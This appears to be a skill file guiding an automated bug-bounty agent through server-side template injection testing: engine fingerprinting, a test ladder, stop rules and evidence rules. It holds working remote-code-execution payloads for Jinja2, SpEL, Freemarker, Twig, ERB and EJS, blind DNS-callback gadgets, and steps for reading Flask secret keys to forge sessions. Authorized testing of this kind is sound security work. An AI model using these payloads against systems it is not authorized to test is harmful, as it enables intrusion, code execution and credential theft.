---
name: ssti
description: SSTI fingerprinting and sandbox escape across Jinja2, Twig, Freemarker, Velocity, Thymeleaf, SpEL, ERB, EJS, Handlebars
class: ssti
tier: conditional
display_name: SSTI (Server-Side Template Injection, Sandbox Escape)
cwe:
- 1336
keywords:
- ssti
- template injection
- server-side template
- sandbox escape
triggers:
- template render
- jinja
- twig
- freemarker
- velocity
- erb
- mustache
- handlebars
- smarty
- thymeleaf
- pebble
closure: template engines render user input only as data (no expression evaluation) on every reachable render path, or execution is proven
---
# Server-Side Template Injection

## When this applies

- A feature lets a tenant or admin **edit the template itself**: email bodies, notification layouts, invoice headers, dashboard widgets, PDF letterheads.
- A **filename, subject, or title** is interpolated into a template that is then rendered — `{{invoice_id}}.pdf`, `Hello {{name}}` in a subject line.
- A **template name or path** is user-controlled (`?theme=`, `?view=`, `?lang=`, `?template=`), even when the template body is fixed.
- Error pages, validation messages, or pagination labels that echo input through the same renderer as the page.
- A **format string** (`%s`, `{}`, `sprintf`) is applied to user input before it reaches a template — the two stages compose.
- Low-code / workflow / marketing-automation builders that expose "personalisation" tokens, and PDF or headless-browser render pipelines fed by them.

## Mature-program reality

A bare `{{7*7}}` on a profile field is now almost always either escaped (XSS-shaped) or evaluated by a **client-side** engine (Angular/Vue) — both are `xss`, not SSTI. What still pays:

1. **Template-source control.** The distinction that decides the finding is whether the attacker controls the *template string* or only a *value bound into it*. `render_template_string(user_input)` is RCE; `render_template("x.html", name=user_input)` is not, no matter what the input contains. Mature programs have fixed the first on public routes and left it on admin, tenant-onboarding, and import paths.
2. **Fragment and layout composition.** Thymeleaf `th:replace`/`th:insert` with a user-influenced fragment expression, Twig `{% include user_var %}`, Freemarker `<#include user_var>`, Velocity `#parse($x)` — the body is trusted, the *selector* is not, and selectors are rarely validated.
3. **Sandbox version gaps.** Jinja2 `|attr` sandbox escape (CVE-2025-27516, fixed 3.1.6), Twig sandbox bypass via `sort`/`filter` arrow functions (CVE-2024-45411, fixed 3.14.0), Thymeleaf `__${...}__` preprocessing. These are one-request checks once you know the version.
4. **Second-order rendering.** A display name stored today is rendered tomorrow by a nightly digest job that uses a different engine and no escaping.

## Fingerprint first

One request with the PortSwigger polyglot, then one arithmetic probe per delimiter family:

```
${{<%[%'"}}%\
```

If it produces a 500, the error text names the engine outright: `jinja2.exceptions.UndefinedError`, `Twig\Error\SyntaxError`, `freemarker.core.InvalidReferenceException`, `org.thymeleaf.exceptions.TemplateProcessingException`, `VelocityException`, `ActionView::Template::Error`.

| Probe | Renders | Engine |
|---|---|---|
| `{{7*7}}` → `49` | expression evaluated | Jinja2 / Twig / Nunjucks / Pebble |
| `{{7*'7'}}` → `7777777` | string repeat | **Jinja2** |
| `{{7*'7'}}` → `49` | numeric coercion | **Twig** |
| `${7*7}` → `49` | `${}` evaluated | Velocity / Freemarker / SpEL / JSP EL / Thymeleaf |
| `#{7*7}` → `49` | `#{}` evaluated | Pug / some Ruby / JSF |
| `<%= 7*7 %>` → `49` | ERB-style | ERB / EJS / Slim |
| `{{= 7*7 }}` → `49` | doT syntax | doT.js |
| `${7*7}` → literal `${7*7}` | not evaluated | not SSTI here — check for `${__...}` preprocessing (Thymeleaf) |

Confirm with a second, different expression (`{{7*8}}` → `56`). A single `49` can be a coincidence, a cached page, or a hard-coded string. Use `verify_canary_or_math(probe_request_id, baseline_request_id, operand_a=7, operand_b=8)` so the differential is recorded, not eyeballed.

**The source-vs-value test.** Send a payload that only works if the *template* is attacker-controlled: `{{7*7}}{{7*7}}` as the whole field. If you get `4949`, the input is being compiled. If you get `{{7*7}}{{7*7}}` back, it is escaped. If you get `49` once and the literal once, you have found a partial-concatenation bug — that is the interesting middle case.

## Test ladder

**Rung 1 — delimiter family (6 requests, parallel).** `{{7*7}}`, `${7*7}`, `#{7*7}`, `<%= 7*7 %>`, `{7*7}`, `@(7*7)`. Oracle: any one evaluates. Stop as soon as one family evaluates; the rest are wasted.

**Rung 2 — engine disambiguation (2 requests).** `{{7*'7'}}` splits Jinja from Twig. For `${}` hits, `${7*7}` evaluating but `${"z".toString()}` erroring suggests Velocity; `T(java.lang.Runtime)` evaluating confirms SpEL. For `<%= %>`, `<%= 7.class %>` returning `Integer` confirms Ruby.

**Rung 3 — reachable globals.** The gadget pool is whatever the framework injects into the context. Probe these before any class walk:

```
{{self}}  {{config}}  {{request}}  {{cycler}}  {{lipsum}}  {{namespace}}   Jinja/Flask
${self}   ${T(java.lang.Class)}   ${application}                            Java/SpEL
<%= self %>  <%= defined?(Rails) %>                                          Ruby
```

`{{config}}` rendering a dict is a Flask app with the default context — `config.SECRET_KEY` is then one expression away and is often the highest-value single read.

**Rung 4 — sandbox state.** Try a benign dunder access and read the error: `{{''.__class__}}`. `UndefinedError` or `SecurityError` means a sandbox; a class repr means no sandbox. In a sandbox, check the version before spending: Jinja2 < 3.1.6 is vulnerable to the `|attr` escape; Twig < 3.14.0 to the `sort`/`filter` bypass. One version read (from a `Server` header, a static asset hash, or a `requirements.txt` leak) decides whether the escape is worth writing.

**Rung 5 — RCE, shortest path per engine.**

```jinja
{{cycler.__init__.__globals__.os.popen('id').read()}}
{{lipsum.__globals__['os'].popen('id').read()}}
{{request.application.__globals__.__builtins__.__import__('os').popen('id').read()}}
```

```spel
${T(java.lang.Runtime).getRuntime().exec('id')}
${new java.util.Scanner(T(java.lang.Runtime).getRuntime().exec('id').getInputStream()).useDelimiter('\\A').next()}
${T(org.apache.commons.io.IOUtils).toString(T(java.lang.Runtime).getRuntime().exec('id').getInputStream())}
```

`Runtime.exec` returns a `Process`; its `toString()` is `Process[pid=...]`, not stdout. The first form proves execution; the Scanner form is what gets you output, and it is available on every JDK without extra jars.

```freemarker
<#assign ex="freemarker.template.utility.Execute"?new()>${ex("id")}
```

Only when `TemplateClassResolver` is `UNRESTRICTED`; the default `SAFER_RESOLVER` blocks `Execute`, `ObjectConstructor`, and `JythonRuntime`. Check before writing the chain.

```twig
{{_self.env.registerUndefinedFilterCallback("system")}}{{_self.env.getFilter("id")}}
```

Twig 1.x only — `_self` is a string in 2.x/3.x. On 2.x/3.x the surface is whatever extensions are loaded (`{{['id']|map('system')|join}}` when a `system`-capable function is registered).

```erb
<%= `id` %>          <%= IO.popen('id').read %>          <%= system('id') %>
```

Backticks and `IO.popen` reflect stdout; `system` returns true/false and writes to the server's stdout, so pair it with OAST.

```ejs
<%= global.process.mainModule.require('child_process').execSync('id').toString() %>
```

**Rung 6 — blind.** When nothing reflects: `{{cycler.__init__.__globals__.__import__('time').sleep(5)}}` and `verify_timing_differential`; or `configure_callback_endpoint` plus a DNS/HTTP fetch from the gadget (`...__import__('socket').gethostbyname('x.<token>')`) and `check_callback_hits`.

### Non-obvious techniques

- **Thymeleaf preprocessing.** `__${T(java.lang.Runtime).getRuntime().exec('id')}__::.x` evaluates during *preprocessing*, before the normal `${}` pass — this is how a "safe" `th:text` becomes RCE when a fragment expression is built from user input. Test any `th:replace`/`th:insert` selector, not just the body.
- **Template-name injection.** `?theme=../../etc/passwd` and `?view={{7*7}}` are different bugs on the same parameter. Engines that resolve names by concatenation (`Twig\Loader\FilesystemLoader`, Freemarker `Configuration.getTemplate`) give you traversal and SSTI from one slot.
- **Format-string composition.** A `%s` or `.format()` applied upstream turns `{0.__class__}` into a live expression in the template stage. Probe with `{0}` and `%s%s%s` before assuming the renderer is the only sink.
- **Django is not RCE but is still a finding.** `{% debug %}` dumps the context; `{{ settings.SECRET_KEY }}` works when `django.template.context_processors.debug` or a custom processor leaks settings. A leaked `SECRET_KEY` forges session cookies — that is `account_takeover`, not SSTI.
- **Error text as the oracle.** A 500 whose message includes `UndefinedError: 'foo' is undefined` proves the engine parsed your expression even when nothing rendered.

### Stop rules

- Input is HTML-escaped and `{{7*7}}` comes back literal in every encoding → not SSTI. One `%7B%7B7*7%7D%7D` and one JSON-escaped variant, then stop.
- `{{7*7}}` → `49` but the value is a **client-side** render (check the response for Angular `ng-` attributes, Vue `{{ }}` in a SPA shell, or a `<script>` template) → `xss`, not SSTI.
- Sandboxed engine, version patched, and no `request`/`config`/`self` in context → the gadget pool is empty. Stop; a custom-filter escape is a research project, not a bounty.
- Freemarker with `SAFER_RESOLVER` and no `?api` → `?new()` is dead. Do not grind `Execute` variants.

## Verification discipline

- Baseline is the same request with a non-expression (`{{7*6}}` → literal, or `hello`). The probe must differ from baseline *and* match the arithmetic.
- Two distinct expressions (`7*7` and `7*8`) rule out a hard-coded `49` in the page.
- Execution claims need one of: command output in the response, a file written to a path you can then read, or an OAST hit correlated to the request. `Process[pid=...]` in the body proves the call ran but not which command — acceptable for a low-severity report, not for critical.
- For blind: 3 baseline + 3 sleep samples, median delta ≥ 4 s, and a `sleep(0)` control back at baseline.
- Never report on a `500` alone. A template syntax error proves parsing, not evaluation.

## Evidence to file

- The exact field, and whether it is template **source** or a bound **value** — the validator will re-check this first.
- Baseline and probe exchange IDs, plus the second arithmetic expression.
- Engine and version, with the source of the version (header, error string, asset hash, leaked lockfile).
- For sandbox escapes: the CVE and the version boundary it depends on.
- For blind: timing distribution and callback hit with the correlation token.
- For `config.SECRET_KEY`: the rendered value and a forged cookie or signed token that the app accepted — that is the impact proof.

## Dead ends

- `{{7*7}}` on a public profile field — escaped or client-side; the 2019 blog post surface.
- Twig 1.x `_self.env` gadgets on any Twig 2/3 target.
- Smarty `{php}` — removed in Smarty 4.
- Freemarker `?new()` with the default `SAFER_RESOLVER`.
- Jinja `{{''.__class__.__mro__[1].__subclasses__()}}` inside `SandboxedEnvironment` — `is_safe_attribute` blocks every dunder; you need the version-specific `|attr` bug or a leaked global.
- Mustache — logic-less by design, no expression evaluation.
- "SSTI" in a Vue/Angular template — that is client-side template injection and belongs in `xss`.
- Kitchen-sink polyglots as the *proof* — they fingerprint, they do not demonstrate impact.

## Chain opportunities

| Primitive | Chains into |
|---|---|
| `ssti_eval` (arithmetic only) | `rce` via the engine's host-language gadget |
| `ssti_config_read` (Flask `config`) | `SECRET_KEY` → forged session → `account_takeover` |
| `ssti_template_name` | path traversal in the loader → `path_traversal_lfi_rfi` |
| `ssti_blind_timing` | OAST exfiltration of env vars → cloud credentials → `ssrf` to metadata |
| `ssti_in_pdf_pipeline` | file read on the render host, often a different network segment than the web tier |

Record `ssti_confirmed`, `ssti_sandboxed`, and `ssti_rce` separately — the sandboxed case is still worth a report at medium, and it tells `synthesize_attack_chains` that the renderer is a live gadget host even if this particular expression is blocked.
